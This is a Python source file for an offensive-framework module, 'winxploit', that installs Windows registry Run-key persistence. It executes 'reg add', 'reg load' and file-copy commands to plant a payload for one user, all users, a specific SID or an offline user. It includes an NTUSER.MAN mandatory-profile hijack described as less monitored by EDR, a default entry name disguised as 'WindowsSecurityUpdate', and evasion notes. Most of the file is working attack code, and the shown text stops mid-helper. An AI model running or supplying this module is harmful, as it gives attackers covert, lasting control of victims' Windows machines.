"""
winxploit.modules.persistence.registry_run - Registry Run Key Persistence
==========================================================================

Establishes persistence by creating a value under the Windows
``Run`` or ``RunOnce`` registry keys (HKCU or HKLM).  When the user logs
on (HKCU) or the machine starts (HKLM), Windows automatically launches
every program listed under these keys.

**Mechanism**:

- ``HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run``
  Values under this key execute in the context of the current user at
  each interactive logon.

- ``HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run``
  Values here execute for *all* users at logon.  Writing to HKLM
  requires local Administrator privileges.

- ``...\\RunOnce`` variant: same behaviour but the entry is deleted by
  Windows after it fires once (useful for one-shot callbacks).

OPSEC considerations:
    - **MEDIUM**: Run keys are well-known persistence locations and are
      actively monitored by most EDR/AV products.  Sysmon Event ID 13
      (Registry Value Set) will capture the modification.  Autoruns and
      similar forensic tools enumerate these keys by default.

Prerequisites:
    - For HKCU: any user-level session.
    - For HKLM: local Administrator access.

MITRE ATT&CK: T1547.001 (Boot or Logon Autostart Execution: Registry
               Run Keys / Startup Folder)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_HKCU_RUN = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
_HKCU_RUNONCE = r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce"
_HKLM_RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
_HKLM_RUNONCE = r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce"

_KEY_MAP: dict[tuple[str, str], str] = {
    ("hkcu", "run"): _HKCU_RUN,
    ("hkcu", "runonce"): _HKCU_RUNONCE,
    ("hklm", "run"): _HKLM_RUN,
    ("hklm", "runonce"): _HKLM_RUNONCE,
}


# ---------------------------------------------------------------------------
# Helper: build the full payload command string
# ---------------------------------------------------------------------------

def _build_payload_value(payload_path: str, payload_args: str | None) -> str:
    """Return the registry value data for the Run key entry."""
    if payload_args:
        return f'"{payload_path}" {payload_args}'
    return f'"{payload_path}"'


class RegistryRunPersistence(BaseModule):
    """Establish persistence via HKCU/HKLM Run or RunOnce registry keys.

    The module creates a named value under the selected registry key that
    points to the attacker payload.  On user logon (HKCU) or system start
    (HKLM), Windows automatically executes the program.  Full cleanup is
    supported by deleting the registry value.

    Workflow:
        1. Validate the target hive and key type.
        2. Check whether the target key already contains a conflicting value.
        3. Write the value with ``reg add``.
        4. Verify the value was written correctly with ``reg query``.
        5. Record the artifact for cleanup tracking.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/registry_run"
    description = (
        "Persist via HKCU/HKLM Run or RunOnce registry keys -- executes "
        "payload at every user logon or system startup"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/001/",
        "https://docs.microsoft.com/en-us/windows/win32/setupapi/run-and-runonce-registry-keys",
        "https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2",
    ]
    mitre_attack = ["T1547.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Sysmon Event ID 13 (Registry Value Set)",
        "Windows Autoruns detection",
        "EDR registry monitoring (CrowdStrike, Defender, SentinelOne)",
        "Registry key modification timestamp",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _value_written: bool
    _reg_key: str
    _value_name: str
    _used_technique: str | None
    _target_sid: str
    _offline_target_user: str

    def __init__(self) -> None:
        self._value_written = False
        self._reg_key = ""
        self._value_name = ""
        self._used_technique = None
        self._target_sid = ""
        self._offline_target_user = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="HIVE",
            description="Registry hive (hkcu = current user, hklm = local machine)",
            option_type=OptionType.ENUM,
            required=True,
            default="hkcu",
            choices=["hkcu", "hklm"],
        )
        self.register_option(
            name="KEY_TYPE",
            description="Key type (run = persistent, runonce = single execution)",
            option_type=OptionType.ENUM,
            required=True,
            default="run",
            choices=["run", "runonce"],
        )
        self.register_option(
            name="VALUE_NAME",
            description="Registry value name (visible in Autoruns)",
            option_type=OptionType.STRING,
            required=True,
            default="WindowsSecurityUpdate",
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Full path to the payload binary on the target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="PAYLOAD_ARGS",
            description="Optional command-line arguments for the payload",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="TECHNIQUE",
            description=(
                "Persistence technique: standard (Run key), "
                "offline_hive (load NTUSER.DAT for offline user), "
                "per_sid (target specific user SID), "
                "ntuser_man (mandatory profile hijack -- less EDR visibility)"
            ),
            option_type=OptionType.ENUM,
            required=True,
            default="standard",
            choices=["standard", "offline_hive", "per_sid", "ntuser_man"],
        )
        self.register_option(
            name="TARGET_USER",
            description=(
                "Target username for offline_hive and ntuser_man techniques "
                "(profile directory name under C:\\Users)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="TARGET_SID",
            description=(
                "Target user SID for per_sid technique. If empty, falls back "
                "to the current user SID"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Determine whether registry Run key persistence is feasible.

        Checks performed:
            1. Validate that the target OS is Windows.
            2. If HKLM is selected, verify Administrator privileges.
            3. Verify the target registry key is accessible.
            4. Check for pre-existing value name conflicts.
        """
        hive = str(self.get_option("HIVE")).lower()
        key_type = str(self.get_option("KEY_TYPE")).lower()
        value_name = self.get_option("VALUE_NAME")
        reg_key = _KEY_MAP.get((hive, key_type))

        if not reg_key:
            return CheckResult.not_vulnerable(
                details=f"Invalid hive/key_type combination: {hive}/{key_type}"
            )

        try:
            # OS check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="Unable to determine OS version"
                )
            if "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be a Windows system"
                )

            # Privilege check for HKLM
            if hive == "hklm":
                priv_ok = await self._is_admin(session)
                if not priv_ok:
                    return CheckResult.not_vulnerable(
                        details=(
                            "HKLM Run key requires local Administrator "
                            "privileges which are not available"
                        )
                    )

            # Verify key is accessible
            stdout, _, rc = await self._exec(
                session, f'reg query "{reg_key}" 2>nul'
            )
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details=f"Unable to access registry key: {reg_key}"
                )

            # Check for existing value
            conflict = await self._value_exists(session, reg_key, value_name)
            if conflict:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Registry key accessible but value '{value_name}' "
                        f"already exists in {reg_key} -- will overwrite"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Registry Run key persistence is available via "
                    f"{reg_key} (value '{value_name}' is free)"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Install registry Run key persistence.

        Routes to the appropriate technique based on the TECHNIQUE option:
        - standard: write directly to HKCU/HKLM Run or RunOnce key
        - offline_hive: load target user's NTUSER.DAT and write Run key
        - per_sid: write to HKU\\<SID>\\...\\Run for a specific user
        - ntuser_man: create NTUSER.MAN mandatory profile with Run key
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Registry Run Key")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        technique = str(self.get_option("TECHNIQUE")).lower()
        hive = str(self.get_option("HIVE")).lower()
        key_type = str(self.get_option("KEY_TYPE")).lower()
        value_name = self.get_option("VALUE_NAME")
        payload_path = self.get_option("PAYLOAD_PATH")
        payload_args = self.get_option("PAYLOAD_ARGS") or ""

        self._value_name = value_name
        self._used_technique = technique
        payload_value = _build_payload_value(payload_path, payload_args)

        output_lines.append(f"[*] Technique     : {technique}")
        output_lines.append(f"[*] Value name    : {value_name}")
        output_lines.append(f"[*] Value data    : {payload_value}")
        output_lines.append("")

        try:
            if technique == "offline_hive":
                result_data = await self._install_offline_persistence(
                    session, output_lines, artifacts, value_name,
                    payload_value, payload_path,
                )
            elif technique == "per_sid":
                result_data = await self._install_per_sid_persistence(
                    session, output_lines, artifacts, value_name,
                    payload_value, payload_path,
                )
            elif technique == "ntuser_man":
                result_data = await self._install_ntuser_man_persistence(
                    session, output_lines, artifacts, value_name,
                    payload_value, payload_path,
                )
            else:
                result_data = await self._install_standard_persistence(
                    session, output_lines, artifacts, hive, key_type,
                    value_name, payload_value, payload_path, payload_args,
                )

            if result_data is None:
                # Sub-method returned a failure result already embedded
                # in output_lines -- build the failure here.
                return ModuleResult.failure(
                    error="Persistence installation failed (see output)",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Registry Run key persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        structured = {
            "technique": technique,
            "value_name": value_name,
            "value_data": payload_value,
            "payload_path": payload_path,
            "payload_args": payload_args,
        }
        structured.update(result_data)

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.001"],
            next_recommended=[
                "persistence/scheduled_task",
                "persistence/com_hijack",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ------------------------------------------------------------------
    # Technique implementations
    # ------------------------------------------------------------------

    async def _install_standard_persistence(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        hive: str,
        key_type: str,
        value_name: str,
        payload_value: str,
        payload_path: str,
        payload_args: str,
    ) -> dict[str, Any] | None:
        """Install persistence via a standard HKCU/HKLM Run or RunOnce key.

        Returns structured data dict on success, or ``None`` on failure
        (error details are appended to *output_lines*).
        """
        reg_key = _KEY_MAP.get((hive, key_type))
        if not reg_key:
            output_lines.append(
                f"[-] Invalid hive/key_type combination: {hive}/{key_type}"
            )
            return None

        self._reg_key = reg_key

        output_lines.append(f"[*] Registry key  : {reg_key}")
        output_lines.append("")

        # Step 1: Check privileges for HKLM
        if hive == "hklm":
            output_lines.append("[*] Verifying Administrator privileges for HKLM ...")
            priv_ok = await self._is_admin(session)
            if not priv_ok:
                output_lines.append(
                    "[-] HKLM Run key requires Administrator privileges"
                )
                return None
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

        # Step 2: Check for existing value
        output_lines.append("[*] Checking for existing value ...")
        exists = await self._value_exists(session, reg_key, value_name)
        if exists:
            output_lines.append(
                f"[!] Value '{value_name}' already exists -- will overwrite"
            )
            backup = await self._read_value(session, reg_key, value_name)
            if backup:
                output_lines.append(f"[*] Existing value data: {backup}")
        else:
            output_lines.append(f"[+] Value '{value_name}' is available")
        output_lines.append("")

        # Step 3: Write the registry value
        output_lines.append("[*] Writing registry value ...")
        write_cmd = (
            f'reg add "{reg_key}" /v "{value_name}" '
            f'/t REG_SZ /d "{payload_value}" /f'
        )
        stdout, stderr, rc = await self._exec(session, write_cmd)

        if rc != 0:
            error_detail = stderr.strip() or stdout.strip()
            output_lines.append(
                f"[-] Failed to write registry value: {error_detail}"
            )
            return None

        self._value_written = True
        output_lines.append("[+] Registry value written successfully")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{reg_key}\\{value_name}",
                action=ArtifactAction.CREATED,
                cleanup_command=(
                    f'reg delete "{reg_key}" /v "{value_name}" /f'
                ),
                description=(
                    f"Run key persistence: {value_name} -> {payload_value}"
                ),
            )
        )
        output_lines.append("")

        # Step 4: Verify
        output_lines.append("[*] Verifying registry value ...")
        readback = await self._read_value(session, reg_key, value_name)
        if readback:
            output_lines.append(f"[+] Verified: {value_name} = {readback}")
        else:
            output_lines.append(
                "[!] Could not verify value (may still be written)"
            )
        output_lines.append("")

        # Step 5: Payload file existence check
        output_lines.append("[*] Checking payload file exists ...")
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "EXISTS" in stdout.upper():
            output_lines.append(f"[+] Payload file confirmed: {payload_path}")
        else:
            output_lines.append(
                f"[!] Payload file not found at {payload_path} -- "
                "ensure it is deployed before next logon"
            )

        # Summary
        output_lines.append("")
        output_lines.append("[*] Persistence trigger:")
        if key_type == "run":
            output_lines.append(
                "    Payload will execute at every user logon"
            )
        else:
            output_lines.append(
                "    Payload will execute once at next logon (RunOnce)"
            )

        if hive == "hkcu":
            output_lines.append("    Scope: current user only")
        else:
            output_lines.append("    Scope: all users on the machine")

        return {
            "hive": hive,
            "key_type": key_type,
            "registry_key": reg_key,
        }

    async def _install_offline_persistence(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        value_name: str,
        payload_value: str,
        payload_path: str,
    ) -> dict[str, Any] | None:
        """Install persistence by loading an offline user's NTUSER.DAT hive.

        This technique works even when the target user is NOT currently
        logged in -- their NTUSER.DAT is loaded as a temporary hive under
        ``HKU\\TempHive``, the Run key is written, and the hive is unloaded.

        Returns structured data dict on success, or ``None`` on failure.
        """
        target_user = self.get_option("TARGET_USER") or ""
        if not target_user:
            output_lines.append(
                "[-] TARGET_USER is required for offline_hive technique"
            )
            return None

        self._offline_target_user = target_user
        hive_path = f"C:\\Users\\{target_user}\\NTUSER.DAT"
        temp_key = r"HKU\TempHive\Software\Microsoft\Windows\CurrentVersion\Run"

        output_lines.append(f"[*] Target user   : {target_user}")
        output_lines.append(f"[*] Hive path     : {hive_path}")
        output_lines.append("")

        # Verify Administrator privileges (required to load hives)
        output_lines.append("[*] Verifying Administrator privileges ...")
        priv_ok = await self._is_admin(session)
        if not priv_ok:
            output_lines.append(
                "[-] Offline hive manipulation requires Administrator privileges"
            )
            return None
        output_lines.append("[+] Administrator privileges confirmed")
        output_lines.append("")

        # Check that the hive file exists
        output_lines.append("[*] Checking hive file exists ...")
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{hive_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "MISSING" in stdout.upper():
            output_lines.append(f"[-] Hive file not found: {hive_path}")
            return None
        output_lines.append(f"[+] Hive file confirmed: {hive_path}")
        output_lines.append("")

        # Load the hive
        output_lines.append("[*] Loading NTUSER.DAT as HKU\\TempHive ...")
        _, stderr, rc = await self._exec(
            session, f'reg load HKU\\TempHive "{hive_path}"'
        )
        if rc != 0:
            output_lines.append(
                f"[-] Failed to load hive: {stderr.strip()}"
            )
            return None
        output_lines.append("[+] Hive loaded successfully")

        try:
            # Write the Run key
            output_lines.append("[*] Writing registry value to loaded hive ...")
            write_cmd = (
                f'reg add "{temp_key}" /v "{value_name}" '
                f'/t REG_SZ /d "{payload_value}" /f'
            )
            stdout, stderr, rc = await self._exec(session, write_cmd)
            if rc != 0:
                output_lines.append(
                    f"[-] Failed to write value: {stderr.strip() or stdout.strip()}"
                )
                return None

            self._value_written = True
            self._reg_key = temp_key
            output_lines.append("[+] Registry value written to offline hive")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{temp_key}\\{value_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=(
                        f'reg load HKU\\TempHive "{hive_path}" && '
                        f'reg delete "{temp_key}" /v "{value_name}" /f && '
                        "reg unload HKU\\TempHive"
                    ),
                    description=(
                        f"Offline hive Run key: {value_name} -> {payload_value} "
                        f"(user: {target_user})"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying value in loaded hive ...")
            readback = await self._read_value(session, temp_key, value_name)
            if readback:
                output_lines.append(f"[+] Verified: {value_name} = {readback}")
            else:
                output_lines.append(
                    "[!] Could not verify value (may still be written)"
                )
        finally:
            # Unload the hive regardless of outcome
            output_lines.append("")
            output_lines.append("[*] Unloading temporary hive ...")
            _, _, rc = await self._exec(session, "reg unload HKU\\TempHive")
            if rc == 0:
                output_lines.append("[+] Hive unloaded successfully")
            else:
                output_lines.append(
                    "[!] Failed to unload hive -- may require manual cleanup"
                )

        output_lines.append("")
        output_lines.append("[*] Persistence trigger:")
        output_lines.append(
            f"    Payload will execute when '{target_user}' logs on"
        )

        return {
            "hive": "hku_offline",
            "target_user": target_user,
            "hive_path": hive_path,
        }

    async def _install_per_sid_persistence(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        value_name: str,
        payload_value: str,
        payload_path: str,
    ) -> dict[str, Any] | None:
        """Install persistence targeting a specific user by their SID.

        Writes to ``HKU\\<SID>\\Software\\Microsoft\\Windows\\CurrentVersion\\Run``.
        If no TARGET_SID is provided, the current user's SID is resolved
        automatically.

        Returns structured data dict on success, or ``None`` on failure.
        """
        target_sid = self.get_option("TARGET_SID") or ""

        if not target_sid:
            # Resolve current user SID
            output_lines.append(
                "[*] No TARGET_SID specified -- resolving current user SID ..."
            )
            stdout, _, rc = await self._exec(
                session, "wmic useraccount where name='%username%' get SID /value"
            )
            if rc != 0 or "SID=" not in stdout.upper():
                # Fallback: whoami /user
                stdout, _, rc = await self._exec(session, "whoami /user")
                if rc != 0:
                    output_lines.append(
                        "[-] Failed to determine current user SID"
                    )
                    return None
                # Parse SID from whoami /user output
                sid_match = re.search(r"(S-1-\d+-\d+(?:-\d+)+)", stdout)
                if not sid_match:
                    output_lines.append(
                        "[-] Could not parse SID from whoami output"
                    )
                    return None
                target_sid = sid_match.group(1)
            else:
                # Parse from wmic output
                sid_match = re.search(r"SID=(S-1-\d+-\d+(?:-\d+)+)", stdout, re.IGNORECASE)
                if not sid_match:
                    output_lines.append(
                        "[-] Could not parse SID from wmic output"
                    )
                    return None
                target_sid = sid_match.group(1)

            output_lines.append(f"[+] Resolved SID: {target_sid}")
        else:
            output_lines.append(f"[*] Using specified SID: {target_sid}")

        self._target_sid = target_sid
        sid_key = f"HKU\\{target_sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"

        output_lines.append(f"[*] Registry key  : {sid_key}")
        output_lines.append("")

        # Verify the SID hive is loaded (user must be logged in or hive loaded)
        output_lines.append("[*] Checking SID hive accessibility ...")
        stdout, _, rc = await self._exec(
            session, f'reg query "HKU\\{target_sid}" 2>nul'
        )
        if rc != 0:
            output_lines.append(
                f"[-] SID hive not loaded for {target_sid} -- "
                "target user may not be logged in.  Consider using "
                "offline_hive technique instead."
            )
            return None
        output_lines.append("[+] SID hive is accessible")
        output_lines.append("")

        # Write the Run key
        output_lines.append("[*] Writing registry value ...")
        write_cmd = (
            f'reg add "{sid_key}" /v "{value_name}" '
            f'/t REG_SZ /d "{payload_value}" /f'
        )
        stdout, stderr, rc = await self._exec(session, write_cmd)
        if rc != 0:
            error_detail = stderr.strip() or stdout.strip()
            output_lines.append(
                f"[-] Failed to write registry value: {error_detail}"
            )
            return None

        self._value_written = True
        self._reg_key = sid_key
        output_lines.append("[+] Registry value written successfully")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.REGISTRY,
                path=f"{sid_key}\\{value_name}",
                action=ArtifactAction.CREATED,
                cleanup_command=(
                    f'reg delete "{sid_key}" /v "{value_name}" /f'
                ),
                description=(
                    f"Per-SID Run key: {value_name} -> {payload_value} "
                    f"(SID: {target_sid})"
                ),
            )
        )
        output_lines.append("")

        # Verify
        output_lines.append("[*] Verifying registry value ...")
        readback = await self._read_value(session, sid_key, value_name)
        if readback:
            output_lines.append(f"[+] Verified: {value_name} = {readback}")
        else:
            output_lines.append(
                "[!] Could not verify value (may still be written)"
            )

        output_lines.append("")
        output_lines.append("[*] Persistence trigger:")
        output_lines.append(
            f"    Payload will execute when SID {target_sid} logs on"
        )

        return {
            "hive": "hku_per_sid",
            "target_sid": target_sid,
            "registry_key": sid_key,
        }

    async def _install_ntuser_man_persistence(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
        value_name: str,
        payload_value: str,
        payload_path: str,
    ) -> dict[str, Any] | None:
        """Install persistence via NTUSER.MAN mandatory profile hijack.

        NTUSER.MAN is a "mandatory profile" hive that Windows loads INSTEAD
        of NTUSER.DAT when the file is present.  This technique is far less
        monitored by EDR products than standard Run key modifications.

        Process:
            1. Copy the target user's NTUSER.DAT to NTUSER.MAN.
            2. Load NTUSER.MAN as a temporary hive.
            3. Write the Run key persistence payload.
            4. Unload the hive.
            5. On next logon Windows sees NTUSER.MAN and loads it instead
               of NTUSER.DAT, executing the payload.

        OPSEC note:
            NTUSER.MAN technique is less monitored than standard Run keys.
            However, the user's profile becomes "mandatory" -- changes made
            during the session are NOT saved back.  Best used for one-shot
            persistence payloads.

        Returns structured data dict on success, or ``None`` on failure.
        """
        target_user = self.get_option("TARGET_USER") or ""
        if not target_user:
            output_lines.append(
                "[-] TARGET_USER is required for ntuser_man technique"
            )
            return None

        self._offline_target_user = target_user
        dat_path = f"C:\\Users\\{target_user}\\NTUSER.DAT"
        man_path = f"C:\\Users\\{target_user}\\NTUSER.MAN"
        temp_key = r"HKU\TempManHive\Software\Microsoft\Windows\CurrentVersion\Run"

        output_lines.append(f"[*] Target user   : {target_user}")
        output_lines.append(f"[*] NTUSER.DAT    : {dat_path}")
        output_lines.append(f"[*] NTUSER.MAN    : {man_path}")
        output_lines.append("")

        # Verify Administrator privileges
        output_lines.append("[*] Verifying Administrator privileges ...")
        priv_ok = await self._is_admin(session)
        if not priv_ok:
            output_lines.append(
                "[-] NTUSER.MAN technique requires Administrator privileges"
            )
            return None
        output_lines.append("[+] Administrator privileges confirmed")
        output_lines.append("")

        # Check NTUSER.DAT exists
        output_lines.append("[*] Checking source NTUSER.DAT exists ...")
        stdout, _, _ = await self._exec(
            session,
            f'if exist "{dat_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "MISSING" in stdout.upper():
            output_lines.append(f"[-] NTUSER.DAT not found: {dat_path}")
            return None
        output_lines.append(f"[+] Source hive confirmed: {dat_path}")
        output_lines.append("")

        # Step 1: Copy NTUSER.DAT to NTUSER.MAN
        output_lines.append("[*] Creating NTUSER.MAN from NTUSER.DAT ...")
        _, stderr, rc = await self._exec(
            session, f'copy /Y "{dat_path}" "{man_path}"'
        )
        if rc != 0:
            output_lines.append(
                f"[-] Failed to copy hive: {stderr.strip()}"
            )
            return None
        output_lines.append("[+] NTUSER.MAN created successfully")

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.FILE,
                path=man_path,
                action=ArtifactAction.CREATED,
                cleanup_command=f'del /f "{man_path}"',
                description=(
                    f"Mandatory profile hive for user '{target_user}'"
                ),
            )
        )
        output_lines.append("")

        # Step 2: Load NTUSER.MAN as temporary hive
        output_lines.append("[*] Loading NTUSER.MAN as HKU\\TempManHive ...")
        _, stderr, rc = await self._exec(
            session, f'reg load HKU\\TempManHive "{man_path}"'
        )
        if rc != 0:
            output_lines.append(
                f"[-] Failed to load hive: {stderr.strip()}"
            )
            return None
        output_lines.append("[+] Mandatory hive loaded successfully")

        try:
            # Step 3: Write persistence payload
            output_lines.append(
                "[*] Writing Run key to mandatory profile hive ..."
            )
            write_cmd = (
                f'reg add "{temp_key}" /v "{value_name}" '
                f'/t REG_SZ /d "{payload_value}" /f'
            )
            stdout, stderr, rc = await self._exec(session, write_cmd)
            if rc != 0:
                output_lines.append(
                    f"[-] Failed to write value: {stderr.strip() or stdout.strip()}"
                )
                return None

            self._value_written = True
            self._reg_key = temp_key
            output_lines.append("[+] Persistence payload written to NTUSER.MAN")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{temp_key}\\{value_name}",
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{man_path}"',
                    description=(
                        f"NTUSER.MAN Run key: {value_name} -> {payload_value} "
                        f"(user: {target_user})"
                    ),
                )
            )

            # Verify
            output_lines.append("[*] Verifying value in mandatory hive ...")
            readback = await self._read_value(session, temp_key, value_name)
            if readback:
                output_lines.append(f"[+] Verified: {value_name} = {readback}")
            else:
                output_lines.append(
                    "[!] Could not verify value (may still be written)"
                )
        finally:
            # Step 4: Unload the hive
            output_lines.append("")
            output_lines.append("[*] Unloading mandatory profile hive ...")
            _, _, rc = await self._exec(
                session, "reg unload HKU\\TempManHive"
            )
            if rc == 0:
                output_lines.append("[+] Hive unloaded successfully")
            else:
                output_lines.append(
                    "[!] Failed to unload hive -- may require manual cleanup"
                )

        output_lines.append("")
        output_lines.append("[*] Persistence trigger:")
        output_lines.append(
            f"    On next logon, Windows will load NTUSER.MAN instead of "
            f"NTUSER.DAT for user '{target_user}'"
        )
        output_lines.append(
            "    The persistence payload will execute from the mandatory profile"
        )
        output_lines.append("")
        output_lines.append("[*] OPSEC notes:")
        output_lines.append(
            "    NTUSER.MAN technique is less monitored than standard Run keys."
        )
        output_lines.append(
            "    However, the user's profile changes will not persist between"
        )
        output_lines.append(
            "    sessions (mandatory profile behavior).  Best used for one-shot"
        )
        output_lines.append(
            "    persistence payloads."
        )

        return {
            "hive": "ntuser_man",
            "target_user": target_user,
            "ntuser_man_path": man_path,
        }

    async def cleanup(self, session: Any) -> bool:
        """Remove the registry Run key value to undo persistence.

        Handles cleanup for all technique types:
        - standard: delete the registry value
        - offline_hive: load hive, remove key, unload
        - per_sid: remove key from HKU\\<SID>
        - ntuser_man: delete the NTUSER.MAN file

        Returns ``True`` if the registry value was successfully removed.
        """
        if not self._value_written:
            return True

        if not self._reg_key or not self._value_name:
            return False

        technique = self._used_technique or "standard"

        try:
            if technique == "ntuser_man":
                return await self._cleanup_ntuser_man(session)
            elif technique == "offline_hive":
                return await self._cleanup_offline_hive(session)
            elif technique == "per_sid":
                return await self._cleanup_per_sid(session)
            else:
                return await self._cleanup_standard(session)
        except Exception:
            return False

    async def _cleanup_standard(self, session: Any) -> bool:
        """Clean up standard Run key persistence."""
        # For RunOnce keys, Windows may have already removed the value
        # after execution.  Check existence first to avoid a noisy
        # failed ``reg delete`` that EDR/Sysmon would log.
        exists = await self._value_exists(
            session, self._reg_key, self._value_name
        )
        if not exists:
            # Value already gone (RunOnce auto-removal or manual cleanup)
            self._value_written = False
            return True

        del_cmd = (
            f'reg delete "{self._reg_key}" /v "{self._value_name}" /f'
        )
        _, _, rc = await self._exec(session, del_cmd)
        if rc == 0:
            self._value_written = False
            return True

        return False

    async def _cleanup_offline_hive(self, session: Any) -> bool:
        """Clean up offline hive persistence by loading hive and removing key."""
        target_user = self.get_option("VALUE_NAME")  # stored for reference
        payload_path = self.get_option("PAYLOAD_PATH") or ""
        # Determine the user profile path
        target = self._offline_target_user or "Default"
        hive_path = f"C:\\Users\\{target}\\NTUSER.DAT"

        # Load the hive
        _, _, rc = await self._exec(
            session, f'reg load HKU\\TempHive "{hive_path}"'
        )
        if rc != 0:
            return False

        try:
            temp_key = r"HKU\TempHive\Software\Microsoft\Windows\CurrentVersion\Run"
            del_cmd = f'reg delete "{temp_key}" /v "{self._value_name}" /f'
            _, _, rc = await self._exec(session, del_cmd)
            return rc == 0
        finally:
            await self._exec(session, "reg unload HKU\\TempHive")
            self._value_written = False

    async def _cleanup_per_sid(self, session: Any) -> bool:
        """Clean up per-SID persistence."""
        sid = self._target_sid
        if not sid:
            return False

        sid_key = f"HKU\\{sid}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
        exists = await self._value_exists(session, sid_key, self._value_name)
        if not exists:
            self._value_written = False
            return True

        del_cmd = f'reg delete "{sid_key}" /v "{self._value_name}" /f'
        _, _, rc = await self._exec(session, del_cmd)
        if rc == 0:
            self._value_written = False
            return True
        return False

    async def _cleanup_ntuser_man(self, session: Any) -> bool:
        """Clean up NTUSER.MAN persistence by deleting the mandatory profile hive."""
        target = self._offline_target_user or "Default"
        man_path = f"C:\\Users\\{target}\\NTUSER.MAN"

        # Delete the NTUSER.MAN file to revert to normal profile loading
        _, _, rc = await self._exec(session, f'del /f "{man_path}"')
        if rc == 0:
            self._value_written = False
            return True

        # Check if already gone
        stdout, _, _ = await self._exec(
            session, f'if exist "{man_path}" (echo EXISTS) else (echo MISSING)'
        )
        if "MISSING" in stdout.upper():
            self._value_written = False
            return True
        return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the current session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        # Check for Administrators group SID with High or System integrity
        return "S-1-5-32-544" in stdout and (
            "high mandatory level" in stdout.lower()
            or "system mandatory level" in stdout.lower()
        )

    async def _value_exists(
        self, session: Any, reg_key: str, value_name: str
    ) -> bool:
        """Return ``True`` if a specific value name exists under a reg key."""
